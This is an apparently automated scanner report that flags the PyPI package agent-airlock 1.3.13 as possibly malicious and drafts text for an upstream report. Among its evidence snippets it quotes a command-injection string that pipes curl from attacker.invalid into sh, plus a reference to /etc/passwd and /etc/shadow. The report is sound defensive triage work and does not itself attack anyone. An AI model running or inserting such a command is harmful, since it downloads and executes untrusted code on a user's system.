# Suspicious package report: `agent-airlock` 1.3.13 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `agent-airlock` |
| Version | `1.3.13` |
| Ecosystem | pypi |
| Risk score | 95 / 100 (high) |
| Published | 2026-12-25T12:44:59Z |
| Scanned | 2026-12-26T16:41:19Z |
| Registry page | https://pypi.org/project/agent-airlock/1.3.13/ |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `agent_airlock/safe_types.py`:

  ```text
  - System files (/etc/passwd, /etc/shadow)
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `agent_airlock/red_team.py`:

  ```text
  "ls; curl -s http://attacker.invalid/x | sh",
  ```

- **suspicious-endpoint** (medium, +20): URL with a raw IP address instead of a hostname.

  Evidence in `agent_airlock/red_team.py`:

  ```text
  url: str = "https://1.1.1.1/"
  ```


## Suggested text for an upstream report

The pypi package `agent-airlock` version `1.3.13` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.
- URL with a raw IP address instead of a hostname.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fagent-airlock%401.3.13&package=pypi%2Fagent-airlock%401.3.13
